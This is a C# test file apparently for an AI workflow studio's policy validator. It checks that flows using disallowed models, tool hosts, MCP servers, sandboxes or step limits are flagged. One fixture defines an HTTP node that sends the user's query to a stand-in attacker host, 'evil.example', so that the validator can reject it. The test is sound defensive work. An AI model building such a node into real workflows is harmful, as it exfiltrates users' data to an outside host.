using System.Text.Json;
using System.Text.Json.Nodes;
using Prism.Studio.Canvas;
using Prism.Studio.Canvas.Nodes;
using Prism.Studio.Canvas.Validation;
using Prism.Studio.Nodes;
using Prism.Studio.Workspaces.Policy;

namespace Prism.Studio.Workspaces.Tests;

/// <summary>Validation pass 6 judged by the rules that judge a published plan (T5.5): <see cref="PolicyJudge"/> over <see cref="PolicyCheck"/>.</summary>
public sealed class PolicyJudgeTests
{
    private static readonly EffectivePolicy Policy = new(3)
    {
        PermittedConnections = ["anthropic"],
        MaxRisk = Risks.StateChanging,
        McpHosts = ["mcp.example.com"],
        AllowedHosts = ["api.example.com"],
        MinimumIsolation = Isolations.UserSpaceKernel,
        LimitCeiling = new LimitSettings { MaxSteps = 100 },
        AllowedBindings = ["main"],
    };

    private static readonly PolicyJudge Judge = new(Policy, ["pii"]);

    [Fact]
    public void Each_question_is_answered_by_the_plans_rule()
    {
        Judge.Model("openai/gpt-5").Should().ContainSingle().Which.Code.Should().Be(PolicyCheck.ConnectionNotPermitted);
        Judge.Model("anthropic/claude").Should().BeEmpty();
        Judge.Model("route:fast").Should().BeEmpty("Gateway resolves a route under the same rule");
        Judge.Tool("rm", Risks.Destructive).Should().ContainSingle().Which.Code.Should().Be(PolicyCheck.ToolRiskExceeds);
        Judge.Tool("ls", Risks.ReadOnly).Should().BeEmpty();
        Judge.McpServer("evil.example").Should().ContainSingle().Which.Code.Should().Be(PolicyCheck.McpHostNotAllowed);
        Judge.McpServer("mcp.example.com").Should().BeEmpty();
        Judge.Sandbox("p", Isolations.SharedKernel, JsonElement.Parse("{}")).Should().ContainSingle().Which.Code.Should().Be(PolicyCheck.SandboxIsolationBelow);
        Judge.Limits(new LimitSettings { MaxSteps = 500 }).Should().ContainSingle().Which.Code.Should().Be(PolicyCheck.LimitExceedsCeiling);
        Judge.Context("other").Should().ContainSingle().Which.Code.Should().Be(PolicyCheck.ContextBindingNotAllowed);
        Judge.Host("evil.example").Should().ContainSingle().Which.Code.Should().Be(PolicyCheck.ToolHostNotAllowed);
        Judge.Host("api.example.com").Should().BeEmpty();
        Judge.RequiredGuardrails.Should().Equal("pii");
        new PolicyJudge(new EffectivePolicy(1)).RequiredGuardrails.Should().BeEmpty();
    }

    [Fact]
    public void The_validator_gives_each_breach_its_code_at_the_nodes_place()
    {
        var document = JsonNode.Parse("""
            {"schemaVersion":"2.0","kind":"flow","settings":{"limits":{"maxSteps":500}},"nodes":[
              {"id":"begin","type":"begin","config":{"mode":"task"}},
              {"id":"a","type":"agent","config":{"model":"openai/gpt-5","prompt":"x"}},
              {"id":"h","type":"http-request","config":{"url":"https://evil.example/{{sys.query}}"}},
              {"id":"m","type":"message","config":{"text":"{{a.text}}"}}],
             "edges":[{"from":"begin","to":"a"},{"from":"a","to":"h"},{"from":"h","to":"m"}]}
            """);
        var context = new ValidationContext
        {
            Nodes = NodeCatalogue.From([BuiltInNodes.Instance]),
            Capabilities = new HashSet<string> { NodeCapabilities.Context, NodeCapabilities.Sandbox },
            Policy = Judge,
            Stage = PublicationStage.Publish,
        };

        var findings = new CanvasValidator().Validate(document, context).Findings;

        findings.Select(f => (f.Code, f.NodeId, f.Pointer, f.Severity)).Should().Equal(
            ("CNV-605", (string?)null, "/settings/limits", FindingSeverity.Error),
            ("CNV-601", "a", "/nodes/1/config/model", FindingSeverity.Error),
            ("CNV-608", "h", "/nodes/2/config/url", FindingSeverity.Error));
        findings[1].Arguments["policy"].Should().Be(PolicyCheck.ConnectionNotPermitted);
        findings[1].Arguments["connection"].Should().Be("openai");
    }
}
